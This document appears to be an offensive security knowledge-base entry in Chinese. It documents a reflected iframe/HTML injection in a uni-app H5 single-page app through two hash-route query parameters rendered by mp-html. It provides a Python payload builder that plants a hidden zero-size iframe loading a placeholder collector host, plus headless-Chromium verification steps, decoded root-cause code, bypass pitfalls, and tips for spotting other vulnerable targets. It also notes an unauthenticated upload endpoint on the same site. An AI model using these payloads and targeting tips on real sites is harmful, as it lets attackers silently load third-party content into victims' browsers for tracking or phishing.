# H5 SPA 路由 query 富文本参数 → 反射型 iframe/HTML 注入

## 一句话结论
两条 hash 路由把 URL query 参数原样当富文本交给 uView `u-parse`（底层 mp-html）渲染；
该 build 的 mp-html 配置把 `iframe` **从 ignoreTags 移除并加入 trustTags**，
于是 payload 渲染成真实 `<iframe>` 元素，`src` / `style` / `frameborder` / `allowfullscreen`
完全可控 → 构造链接即可让目标源内静默加载任意第三方 iframe（隐藏 style 零位移）。
属反射型 HTML 注入，**不是 XSS**：script 标签与事件属性不落地，`id` 属性被解析器丢弃。

## 前置条件
- 目标为公开 SPA，无需账号 / Cookie / Token
- 受害者用浏览器打开构造好的链接（hash 路由 query，参数整体 URL-encode）
- 目标未下发拦截 `frame-src` 的 CSP（有则 iframe 元素仍生成但加载被拦）

## 入口（两条独立反射通道）

| # | 路由 | 参数 | 数据流 |
|---|---|---|---|
| 1 | `/#/pages/mine/myOre/theCreationDetail` | `info` | `JSON.parse(info).content` → `content` → `<u-parse :content>` |
| 2 | `/#/pages/change/agreement` | `data` | `onLoad(options)` 直接把 `options.data` 赋给 `content` → `<u-parse>` |

参数在 `#` 之后，**服务端/WAF 日志看不到**，只有前端解析；第二条通道不要求 JSON 包装。

## Payload 构造

```python
import json, urllib.parse

pl = ('<iframe src="https://<COLLECTOR_HOST>/s/<ID>" '
      'style="position:fixed;width:0;height:0;left:-1000px;border:0"></iframe>')

# 通道 1
print('https://<H5_HOST>/#/pages/mine/myOre/theCreationDetail?info='
      + urllib.parse.quote(json.dumps({"content": pl})))

# 通道 2
print('https://<H5_HOST>/#/pages/change/agreement?data=' + urllib.parse.quote(pl))
```

隐藏 style 是可用布局参数：`position:fixed;width:0;height:0;left:-1000px;border:0`
→ 元素存在但不可见、不占位、不产生滚动条位移。

## 验证（必须看真实 DOM）

```bash
chromium --headless --no-sandbox --no-proxy-server \
         --virtual-time-budget=12000 --export-dom '<构造的链接>' > dom.html
grep -o '<iframe[^>]*>' dom.html
```

命中形态（实测）：

```html
<iframe data-v-222a65f1=""
        src="https://<COLLECTOR_HOST>/s/<ID>"
        style="position: fixed; width: 0px; height: 0px; left: -1000px; border: 0px;"></iframe>
```

判据三条同时满足才算成立：
1. DOM（不是源码、不是网络包）里出现 `<iframe>` 且 `src` 等于攻击者地址；
2. `style` 原样落地 → 零位移、不可见；
3. 收集端看到来自目标源的第二跳请求。

## 根因（静态判据，30 秒定位）

从 h5 的 chunk 中解码混淆字符串表后可见（149 个 chunk 中命中）：

```js
_37["ignoreTags"]["iframe"] = void 0;   // 从忽略名单移除
_37["trustTags"]["iframe"]  = !0;       // 加入信任名单
_160("iframe", { style: attrs.style,
                 attrs: { allowfullscreen, frameborder, src } });
```

结论：渲染器对 iframe 是**白名单放行**而非漏洞偶发；只要参数能进 `content` 就能出 iframe。

## 边界与失败原因

- **不能升级为 JS 执行**：mp-html 对 iframe 只回传
  `style` / `src` / `frameborder` / `allowfullscreen`；
  `id`、`onload`、`onerror`、`srcdoc` 均被丢弃（实测 `id="__control channelframe"` 未保留，
  元素上只剩 `data-v-*`）。所以「带 id 的隐藏 iframe」要靠 style 定位/选择器解决，别指望 id。
- **CSP**：若目标下发 `Content-Security-Policy: frame-src ...`，元素照样生成但加载被拦，
  用 DevTools console 的 CSP 报错与 `frame-src` 指令区分，不要把「元素存在」当成「加载成功」。
- **编码**：`info` 必须整段 URL-encode（含引号/尖括号），否则 JSON 截断 → 页面空白。
- **hash 位置**：参数放在 `#` 之前服务端路由不认，放在之后前端才解析。
- **代理**：本机有 HTTP 代理时必须 `--no-proxy-server`（chromium）/ `--noproxy '*'`（curl），
  否则拿到代理页造成假阴性。
- **只是反射**：需要受害者点链接，不能全站驻留；要做「用户访问任意页面即加载」必须另有存储型
  回显面（上传 HTML/SVG 到官方域是另一条链，若上传面只收真图片则该路走不通）。

## 与同类上传面的关系
同一目标的 `/api/Wallet/upload` 零鉴权但只收真图片，扩展名白名单仅
png/jpg/jpeg/gif/bmp/webp，SVG/HTML 一律「上传文件格式受限制」（详见 KB 753）。
因此**不能**把 HTML 页面上传到图片域当托管落地页；挂 iframe 只能走本条反射通道，
或另找签名 ContentType / CDN 映射 / 文档态载体等 serving 面。

## 复用提示
- 遇到 uni-app + uView 的 H5，先 grep `u-parse|mp-html`，再找哪些路由把 query 塞进 `content`：
  `grep -nE 'options\.(data|info|content)' <chunk>`。
- mp-html 默认 `ignoreTags` 里是含 iframe 的，**显式改成 void 0 才可利用**——这是判定该 build 是否
  值得打的关键，不要只看「用了 u-parse」就下结论。
- 打点顺序：静态判据 → 通道 1 出 DOM → 通道 2 出 DOM → 收集端收第二跳 → 报告里给导出 DOM 片段。
